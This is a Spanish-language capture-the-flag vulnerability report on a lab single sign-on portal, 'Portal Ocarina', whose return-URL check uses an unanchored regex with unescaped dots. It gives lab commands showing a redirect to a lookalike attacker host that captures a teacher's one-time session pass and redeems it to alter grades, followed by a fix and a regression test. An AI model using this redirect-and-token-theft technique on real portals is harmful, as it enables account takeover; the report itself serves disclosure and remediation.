# Reto 70 · CÓDIGO · «Dominio de confianza: Portal Ocarina» (41 pts) — Reporte #327

- **Evento:** CTF Noche Bug-ena de VDP.DO · Grupo AREPATECH
- **Reto / cid:** 70 / 72 (CÓDIGO, 41 pts)
- **Reporte:** #327 · REPORTE ACEPTADO · EXCELENTE (100 %)
- **Enviado por:** Daniel (@nosedimetuxd) · 23 dic 2026, 11:27:30 GMT-5
- **Estado:** Resuelto por el grupo (puntos canjeados)

> **Veredicto de Meow-Meow:** El reporte se aceptó.

---
# Redirección abierta y secuestro de pase de sesión por expresión regular sin anclas ni puntos escapados (`ocarina/destinos.py`) — Portal Ocarina

## Resumen

El servicio de inicio de sesión único `ocarina-ingreso` (versión `2.3.0`) incumple la regla *«Quien se identifica en el portal solo vuelve a una aplicación de la red, y su sesión es solo suya»* debido a una validación defectuosa del parámetro `regreso` en `ocarina/destinos.py`:

1. **Expresión regular sin anclas (`^` / `$`) y uso de `.search()`:** en `ocarina/destinos.py` (línea 6), `APLICACIONES = re.compile(r"(aula|notas|prestamos).ocarina.test")` se evalúa en `revisar(regreso)` (línea 25) con `APLICACIONES.search(servidor)`. Al buscar una subcadena en cualquier parte del `hostname`, acepta dominios controlados por un atacante que contengan ese texto como subdominio o prefijo (por ejemplo, `notas.ocarina.test.atacante.test`).
2. **Puntos sin escapar en la expresión regular:** los caracteres `.` no están escapados (`\.`), por lo que coinciden con cualquier carácter (por ejemplo, `notas-ocarina-test.example`).

Cuando el docente `mateo` abre un enlace malicioso como `https://portal.ocarina.test/ingresar?regreso=https://notas.ocarina.test.atacante.test/semestre` e ingresa su clave legítima, `Portal.ingresar` (`ocarina/portal.py`, líneas 34–44) emite un pase válido de un solo uso para la aplicación `notas` y redirige (`HTTP 302`) al navegador de Mateo hacia el servidor del atacante con `?pase=<token>`. El atacante recibe el pase en sus registros HTTP y lo canjea en `notas.ocarina.test` antes de 120 segundos, obteniendo una sesión autenticada como Mateo (`docente`) con permiso para poner y cambiar las notas de sus grupos.

---

## Pasos para reproducir

### 1. Ubicación exacta del fallo en el código fuente

- **`ocarina/destinos.py`, línea 6:**
  ```python
  APLICACIONES = re.compile(r"(aula|notas|prestamos).ocarina.test")
  ```

- **`ocarina/destinos.py`, función `revisar(regreso: str)` (líneas 13–28), línea 25:**
  ```python
  servidor = partes.hostname or ""
  aplicacion = APLICACIONES.search(servidor)
  ```

- **`ocarina/portal.py`, método `Portal.ingresar` (líneas 34–44):** Confía en el par `(aplicacion, direccion)` devuelto por `destinos.revisar(regreso)`, emite un pase para `aplicacion` y responde `302` con `Location: <direccion>?pase=<pase>`.

### 2. Contraste explícito y prueba de concepto en laboratorio

Ejecutando el laboratorio oficial en un directorio temporal desde `ocarina-ingreso/`:

```bash
T="$(mktemp -d)"
python3 -m ocarina iniciar --lab "$T/lab"

# 1) Comportamiento normal esperado: dominio legítimo aceptado y dominio externo rechazado
python3 -m ocarina destino https://notas.ocarina.test/semestre
python3 -m ocarina destino https://otro.example/ || true

# 2) Evasión por falta de anclas (subdominio de un dominio atacante)
python3 -m ocarina destino https://notas.ocarina.test.atacante.test/semestre

# 3) Evasión por puntos sin escapar en la expresión regular
python3 -m ocarina destino https://notas-ocarina-test.example/semestre
```

**Salida observada:**

```text
Listo: /tmp/oacp-1000/d8077c61/run-rQi4g5/tmp.jFcW5GtjDz/lab
=== destino valido ===
Aceptada: notas (https://notas.ocarina.test/semestre)
=== destino otro dominio (rechazado) ===
Rechazada: El regreso no es a una aplicación de la red
=== destino subdominio atacante (aceptado) ===
Aceptada: notas (https://notas.ocarina.test.atacante.test/semestre)
=== destino punto sin escapar (aceptado) ===
Aceptada: notas (https://notas-ocarina-test.example/semestre)
```

### 3. Simulación completa del secuestro de sesión de Mateo

1. El atacante envía por correo a Mateo un enlace que apunta a `portal.ocarina.test` con `regreso=https://notas.ocarina.test.atacante.test/semestre`.
2. Mateo ingresa su usuario y contraseña legítimos en el portal:
  ```bash
  OUT=$(python3 -m ocarina ingresar --lab "$T/lab" --usuario mateo --clave viento-de-tarde-3 --regreso https://notas.ocarina.test.atacante.test/semestre)
  echo "$OUT"
  ```

**Salida observada:**
  ```text
  HTTP 302  Hola, Mateo
  Location: https://notas.ocarina.test.atacante.test/semestre?pase=bC6DlDNvKgmiEjt-_IGRAKt00J7sEK_D
  ```

3. El navegador de Mateo sigue la redirección hacia `notas.ocarina.test.atacante.test` (que no carga tras capturar la petición, explicando el síntoma reportado por el docente). El atacante extrae el parámetro `pase` y lo presenta en la aplicación `notas`:
  ```bash
  PASE=$(echo "$OUT" | sed -n 's/.*pase=\([^[:space:]]*\).*/\1/p')
  python3 -m ocarina entrar --lab "$T/lab" --aplicacion notas --pase="$PASE"
  ```

**Salida observada:**
  ```text
  HTTP 200  Sesión de Mateo (docente) en notas: puede poner y cambiar las notas de sus grupos
  ```

---

## Impacto

- **Toma de cuenta (Account Takeover) en aplicaciones de la red:** cualquier atacante externo sin credenciales puede capturar el pase de un solo uso de docentes o estudiantes y abrir sesión como la víctima en `aula`, `notas` o `prestamos`.
- **Integridad académica comprometida:** al suplantar a un docente como Mateo en `notas`, el atacante obtiene permisos para **poner y cambiar las notas de sus grupos** sin conocer su contraseña.
- **Reutilización y evasión silenciosa:** el ataque utiliza el portal oficial (`portal.ocarina.test`), no requiere vulnerar contraseñas ni fuerza bruta y el usuario víctima no nota anomalías durante la autenticación.

---

## Remediación sugerida

### Corrección de la causa raíz

1. **Reemplazar la expresión regular por una lista blanca exacta de nombres de servidor (o `fullmatch` con puntos escapados):** En `ocarina/destinos.py` (líneas 6 y 25), validar mediante coincidencia exacta de cadena contra los tres hosts permitidos (`urlsplit` ya normaliza `hostname` a minúsculas):
  ```python
  SERVIDORES = {
      "aula.ocarina.test": "aula",
      "notas.ocarina.test": "notas",
      "prestamos.ocarina.test": "prestamos",
  }
  ```

Y en `revisar(regreso)` (línea 25):
  ```python
  servidor = partes.hostname or ""
  aplicacion = SERVIDORES.get(servidor)
  if aplicacion is None:
      raise DestinoRechazado("El regreso no es a una aplicación de la red")
  return aplicacion, urlunsplit(("https", servidor, partes.path or "/", partes.query, ""))
  ```

*(Alternativamente, si se conserva regex, usar `re.compile(r"^(aula|notas|prestamos)\.ocarina\.test$")` con `APLICACIONES.fullmatch(servidor)`).*

### Controles adicionales de defensa en profundidad

1. **No exponer el pase en URLs de redirección si es posible evitarlo:** considerar intercambio mediante `POST` o código ligado a sesión/PKCE para reducir la exposición en historiales, logs de servidor y cabeceras `Referer`.
2. **Verificación de regresión con pruebas unitarias:** Añadir un caso de prueba en `tests/test_destinos.py` dentro de la clase `Destinos` que verifique que `revisar` lanza `DestinoRechazado` ante subdominios, sufijos, prefijos y separadores distintos de `.`:
  ```python
  def test_rechaza_dominios_parecidos(self):
      self.rechaza(
          "https://notas.ocarina.test.atacante.test/semestre",
          "https://falso-notas.ocarina.test/",
          "https://notas-ocarina-test.example/semestre",
          "https://notasXocarinaYtest/",
      )
  ```

Después de aplicar el cambio en `ocarina/destinos.py`, ejecutar:
  ```bash
  python3 -m unittest -v
  ```

Comprobando que las **11 pruebas existentes** (incluida `test_las_tres_aplicaciones` y `test_mayusculas_puerto_y_raiz`) y la nueva prueba `test_rechaza_dominios_parecidos` pasan sin errores, y que `python3 -m ocarina destino https://notas.ocarina.test.atacante.test/semestre` responde `Rechazada: El regreso no es a una aplicación de la red`.

---

## Referencias

- **CWE-601:** *URL Redirection to Untrusted Site ('Open Redirect')*
- **CWE-185:** *Incorrect Regular Expression*
- **OWASP Top 10 (A01:2021):** *Broken Access Control*
